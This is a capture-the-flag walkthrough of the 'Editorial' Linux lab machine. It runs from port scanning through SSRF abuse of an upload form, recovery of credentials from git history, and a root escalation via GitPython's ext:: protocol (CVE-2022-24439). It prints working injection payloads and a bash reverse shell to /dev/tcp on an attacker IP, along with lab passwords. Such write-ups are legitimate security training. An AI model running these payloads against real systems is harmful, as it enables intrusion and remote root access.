**Operating system:** Linux
**Difficulty:** Easy

## 1. Reconnaissance

### 1.1. Port scanning

We start with a RustScan port scan to identify the services available on the target machine.

```
# rustscan to scan the target's ports
rustscan -a $target --ulimit 5000 -g > scan.txt

# save the output in the ports variable
set ports (grep -oP '\[\K[^\]]+' scan.txt)
```

Once the ports are identified, we use Nmap to get more detailed information about the services and their versions.

```
nmap -p$ports -sSVC -oN scan2.txt $target -vvv
```

Output:

```
PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 63 OpenSSH 8.9p1 Ubuntu 3ubuntu0.7 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 0d:ed:b2:9c:e2:53:fb:d4:c8:c1:19:6e:75:80:d8:64 (ECDSA)
|   256 0f:b9:a7:51:0e:00:d5:7b:5b:7c:5f:bf:2b:ed:53:a0 (ED25519)
80/tcp open  http    syn-ack ttl 63 nginx 1.18.0 (Ubuntu)
| http-methods:
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-server-header: nginx/1.18.0 (Ubuntu)
|_http-title: Did not follow redirect to http://editorial.htb
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

We notice the machine has an associated domain: `editorial.htb`. To access the website correctly, we add it to our `/etc/hosts` file.

```
echo '10.129.161.210 editorial.htb' | sudo tee -a /etc/hosts
```

### 1.2. Service enumeration

We continue by identifying the technologies used by the web server with WhatWeb.

```
whatweb http://editorial.htb
http://editorial.htb [200 OK] Bootstrap, Country[RESERVED][ZZ], HTML5, HTTPServer[Ubuntu Linux][nginx/1.18.0 (Ubuntu)], IP[10.129.161.210], Title[Editorial Tiempo Arriba], X-UA-Compatible[IE=edge], nginx[1.18.0]
```

We did not find information pointing directly to a vulnerable version of the identified technologies, so we continue enumerating the web content.

#### 1.2.1. Web fuzzing

We use FFUF to discover directories and resources available on the server.

```
ffuf -c -ic -u http://editorial.htb/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt

upload                  [Status: 200, Size: 7140, Words: 1952, Lines: 210, Duration: 123ms]
about                   [Status: 200, Size: 2939, Words: 492, Lines: 72, Duration: 191ms]
```

Reviewing the `upload` directory, we find a page that lets us submit a book to the publisher. We decide to intercept the request with Burp Suite to analyse the parameters the server receives.

<img src="/budahacksecurity/uploads/md_images/editorial/editorial-1.png" style="max-width:100%; border-radius:8px;">

Something that caught our attention was that the form allowed us to provide a URL related to the book's information.

This made us suspect that the server might be making HTTP requests to user-supplied addresses. For that reason, we decided to check whether an SSRF vulnerability existed.

## 2. Exploitation

### 2.1. Identifying SSRF

SSRF (*Server-Side Request Forgery*) is a vulnerability that lets an attacker make an application send requests from the server itself to an address indicated by the user.

This can be dangerous because the server might have access to internal resources that are not reachable from the outside.

To check this, we start a local HTTP server on our attacking machine.

```
python -m http.server 80
```

Then we send a request from the form pointing a URL at our server.

When the request comes in, we observe an incoming connection from the target machine's IP address.

```
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
10.129.161.210 - - [27/Dec/2026 16:13:09] code 404, message File not found
10.129.161.210 - - [27/Dec/2026 16:13:09] "GET /book.php HTTP/1.1" 404 -
```

Although the server responded with a 404 error, this does not mean the test failed. The important thing is that we received a connection from the target machine.

This confirms that the backend makes HTTP requests using the URL we provide in the form. Therefore, we have identified an SSRF vulnerability.

### 2.2. Enumerating internal ports

Once the SSRF was confirmed, we decided to use it to investigate the services that might be listening locally on the machine.

First we generate a list of ports to enumerate.

```
seq 1 10000 > ports.txt
```

Next, we capture the form request with Burp Suite and modify it so the `bookurl` parameter points at `127.0.0.1`, using `FUZZ` as the marker for the port we want to test.

```
POST /upload-cover HTTP/1.1
Host: editorial.htb
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryJTNAQpf0YmaJcCfP
Connection: close

------WebKitFormBoundaryJTNAQpf0YmaJcCfP
Content-Disposition: form-data; name="bookurl"

http://127.0.0.1:FUZZ
------WebKitFormBoundaryJTNAQpf0YmaJcCfP
Content-Disposition: form-data; name="bookfile"; filename=""
Content-Type: application/octet-stream


------WebKitFormBoundaryJTNAQpf0YmaJcCfP--
```

Then we run FFUF using the saved request to test the different internal ports.

```
ffuf -c -ic -request req.txt -request-proto http -w ports.txt -mc all -fs 61

5000                    [Status: 200, Size: 51, Words: 1, Lines: 1, Duration: 323ms]
```

We found a different response on port `5000`. This told us there was probably an internal service listening on that port.

### 2.3. Enumerating the internal API

Using the SSRF, we accessed the internal service on port 5000 through the upload form.

Reviewing the application's responses, we found an internal API that exposed information about different routes and resources of the platform.

<img src="/budahacksecurity/uploads/md_images/editorial/editorial-2.png" style="max-width:100%; border-radius:8px;">

Among the available resources, the endpoint related to messages for new authors caught our attention.

When we requested the authors' information, we found a message that contained access credentials.

<img src="/budahacksecurity/uploads/md_images/editorial/editorial-3.png" style="max-width:100%; border-radius:8px;">

These credentials belonged to the user `dev`.

With the information obtained, we were able to connect over SSH and access the system as that user.

## 3. Post-exploitation

### 3.1. Enumerating users

Once inside the machine as `dev`, we started enumerating the system to identify other users and possible paths for privilege escalation.

We ran the following command to show the users that have a Bash shell assigned:

```
dev@editorial:~$ cat /etc/passwd | grep /bin/bash | cut -d ":" -f1
root
prod
dev
```

We found three relevant users: `root`, `prod` and `dev`.

The `prod` user caught our attention because we did not yet have access to its account. We decided to keep investigating the available files and directories.

### 3.2. Enumerating the Git history

During enumeration we found a Git repository inside the application directory:

```
/home/dev/apps/.git
```

Git repositories store the project's change history. This means that even if a developer removes sensitive information from the current code, that information might still be available in previous versions.

We decided to review the commit history to investigate the changes made to the application.

```
git log
commit 8ad0f3187e2bda88bba85074635ea942974587e8 (HEAD -> master)
Author: dev-carlos.valderrama <dev-carlos.valderrama@tiempoarriba.htb>
Date:   Sun Apr 30 21:04:21 2023 -0500

    fix: bugfix in api port endpoint

commit b73481bb823d2dfb49c44f4c1e6a7e11912ed8ae
Author: dev-carlos.valderrama <dev-carlos.valderrama@tiempoarriba.htb>
Date:   Sun Apr 30 20:55:08 2023 -0500

    change(api): downgrading prod to dev

    * To use development environment.
```

One of the commits that caught our attention the most was `b73481bb823d2dfb49c44f4c1e6a7e11912ed8ae`, whose description indicated that the configuration had been changed from production to development.

This made us suspect that during that change some sensitive data could have been modified, such as a user's credentials.

To check this, we reviewed the changes introduced in that commit.

```
dev@editorial:~/apps/.git$ git show b73481bb823d2dfb49c44f4c1e6a7e11912ed8ae

diff --git a/app_api/app.py b/app_api/app.py
@@ -64,7 +64,7 @@ def index():
 @app.route(api_route + '/authors/message', methods=['GET'])
 def api_mail_new_authors():
     return jsonify({
-        '...Username: prod\nPassword: 080217_Producti0n_2023!@\n...'
+        '...Username: dev\nPassword: dev080217_devAPI!@\n...'
     }) # TODO: replace dev credentials when checks pass
```

Reviewing the change, we found that the message previously contained the `prod` user's credentials. Even though they were later replaced with the `dev` credentials, the old value was still stored in the Git history.

This way we recovered the `prod` user's password:

```
Username: prod
Password: 080217_Producti0n_2023!@
```

This finding let us move from `dev` to `prod`.

### 3.3. Accessing the prod user

We used the credentials found to switch to the `prod` user.

```
su prod
password: ********
```

Once inside, we continued enumerating the permissions this account had in order to identify possible privilege escalation opportunities.

### 3.4. Privilege escalation: from prod to root

The next step was to check which commands the `prod` user could run with administrative privileges.

For that we used:

```
sudo -l
```

We found that the `prod` user was allowed to run a Python script as `root`:

```
(root) /usr/bin/python3 /opt/internal_apps/clone_changes/clone_prod_change.py *
```

This means we can run that program with administrator privileges and, in addition, provide it with arguments.

We decided to analyse the script to understand what it did and whether any of its parameters could be controlled by us.

The file is located at:

```
/opt/internal_apps/clone_changes/clone_prod_change.py
```

The script uses GitPython to clone a repository. The important thing is that it receives the repository URL as an argument and then passes it to the `clone_from()` method.

In addition, we found that the clone operation explicitly enables the following option:

```
protocol.ext.allow=always
```

This setting is especially important because it allows the use of Git's `ext::` protocol.

Normally, Git uses protocols such as HTTP, HTTPS or SSH to communicate with remote repositories. However, `ext::` allows an external program to be run as the transport mechanism.

The security problem appears because three conditions are met:

1. We can control the URL the script receives.
2. The script allows the external `ext::` protocol to be used.
3. The program is run as `root` through `sudo`.

Therefore, we can provide a specially crafted URL to make Git run an external command.

Since the process runs with administrator privileges, the command will also run with those privileges.

#### Exploitation

To check that we could run commands as `root`, we used the following command:

```
prod@editorial:~$ sudo /usr/bin/python3 /opt/internal_apps/clone_changes/clone_prod_change.py 'ext::sh -c id% >% /tmp/ext-proof'
```

The command uses `ext::` to tell Git it must run an external program.

The `sh -c` part allows a command to be run through a shell. For its part, `%` represents a literal space inside the `git-remote-ext` protocol arguments.

In this case, we run `id` and redirect its output to `/tmp/ext-proof`.

Although Git may end up showing an error while trying to complete the clone, this does not mean the command was not run. The external command starts before Git checks whether the remote process responds correctly to the Git protocol.

Reviewing the generated file, we found:

```
uid=0(root) gid=0(root) groups=0(root)
```

This confirmed we had managed to run commands with `root` privileges.

The mechanism used corresponds to command execution through Git's external protocol, associated in this scenario with the GitPython vulnerability CVE-2022-24439.

#### Getting a root shell

After confirming that we could run commands as administrator, the next goal was to get an interactive shell.

For that we prepared a listener on our attacking machine and used the following command from the `prod` session:

```
prod@editorial:~$ sudo /usr/bin/python3 /opt/internal_apps/clone_changes/clone_prod_change.py 'ext::bash -c bash% -i% >&% /dev/tcp/10.10.17.211/4444% 0>&1'
```

The goal is for Bash to establish a connection to our attacking machine and redirect its input and output through it.

This way, we can interact with the remote terminal from our own machine.

<img src="/budahacksecurity/uploads/md_images/editorial/editorial-4.png" style="max-width:100%; border-radius:8px;">

With this we obtained a root shell and were able to read the root flag, completing the Editorial machine.
